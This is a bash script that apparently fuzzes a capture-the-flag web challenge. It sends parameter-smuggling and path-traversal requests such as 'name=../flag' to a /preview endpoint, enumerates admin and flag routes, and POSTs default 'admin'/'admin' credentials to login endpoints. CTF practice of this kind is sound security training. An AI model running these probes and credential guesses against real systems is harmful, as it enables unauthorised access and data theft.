#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34116}"
out_dir="$(cd "$(dirname "$0")" && pwd)/handler_probe"
mkdir -p "$out_dir"

queries=(
  "/preview?file=/assets/manual.css;handler=component;name=auth"
  "/preview?file=/assets/manual.css;handler=component;component=auth"
  "/preview?file=/assets/manual.css;handler=component;default_name=auth"
  "/preview?file=/assets/manual.css;handler=component;module=auth"
  "/preview?file=/assets/manual.css;handler=component;id=auth"
  "/preview?file=/assets/manual.css;handler=component;path=auth"
  "/preview?file=/assets/manual.css;handler=component;file=auth"
  "/preview?file=/assets/manual.css;name=auth;handler=component"
  "/preview?file=/assets/manual.css;component=auth;handler=component"
  "/preview?file=/assets/manual.css;handler=component&name=auth"
  "/preview?file=/assets/manual.css;handler=component&component=auth"
  "/preview?file=/assets/manual.css;handler=component&component_name=auth"
  "/preview?file=/assets/manual.css;handler=component&default_name=auth"
  "/preview?file=/assets/manual.css;handler=component&module=auth"
  "/preview?file=/assets/manual.css;handler=component&id=auth"
  "/preview?file=/assets/manual.css;handler=component&path=auth"
  "/preview?file=/assets/manual.css;handler=component&file=auth"
  "/preview?file=/assets/manual.css;handler=component&name=../flag"
  "/preview?file=/assets/manual.css;handler=component&name=/flag"
  "/preview?file=/assets/manual.css;handler=component&name=flag"
  "/preview?file=/assets/manual.css;handler=component&name=auth/../flag"
)

routes=(
  "/api/info"
  "/api/auth"
  "/api/auth/"
  "/api/login"
  "/api/check"
  "/api/verify"
  "/api/flag"
  "/flag"
  "/flag.txt"
  "/admin"
  "/admin/"
  "/login"
  "/vault"
  "/vault/"
  "/component-vault"
)

post_routes=(
  "/api/auth"
  "/api/login"
  "/api/check"
  "/api/verify"
  "/admin"
  "/login"
)

emit_req() {
  local method="$1"
  local target="$2"
  local data="${3:-}"
  local label="$4"
  local safe
  safe="$(printf '%s_%s_%s' "$method" "$label" "$target" | sed 's#[/?&=:%;{}" ,]#_#g')"
  local body="$out_dir/${safe}.body"
  local headers="$out_dir/${safe}.headers"
  local code
  if [[ "$method" == POST ]]; then
    code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' -X POST -H 'Content-Type: application/json' --data "$data" "$base$target" || true)"
  else
    code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$target" || true)"
  fi
  local bytes
  bytes="$(wc -c < "$body" | tr -d ' ')"
  printf '%-90s code=%s bytes=%s' "$method $target" "$code" "$bytes"
  if [[ "$bytes" -gt 0 && "$bytes" -le 700 ]]; then
    printf ' body='
    tr '\n' ' ' < "$body" | head -c 360
  fi
  printf '\n'
}

{
  printf 'base=%s\n\n' "$base"
  printf 'Component handler parameter probes:\n'
  for q in "${queries[@]}"; do emit_req GET "$q" "" q; done
  printf '\nRoute probes:\n'
  for r in "${routes[@]}"; do emit_req GET "$r" "" route; done
  printf '\nJSON auth probes:\n'
  for r in "${post_routes[@]}"; do
    emit_req POST "$r" '{"username":"admin","password":"admin"}' post_admin
    emit_req POST "$r" '{"user":"admin","pass":"admin"}' post_user
    emit_req POST "$r" '{"token":"admin"}' post_token
  done
} | tee "$out_dir/summary.txt"
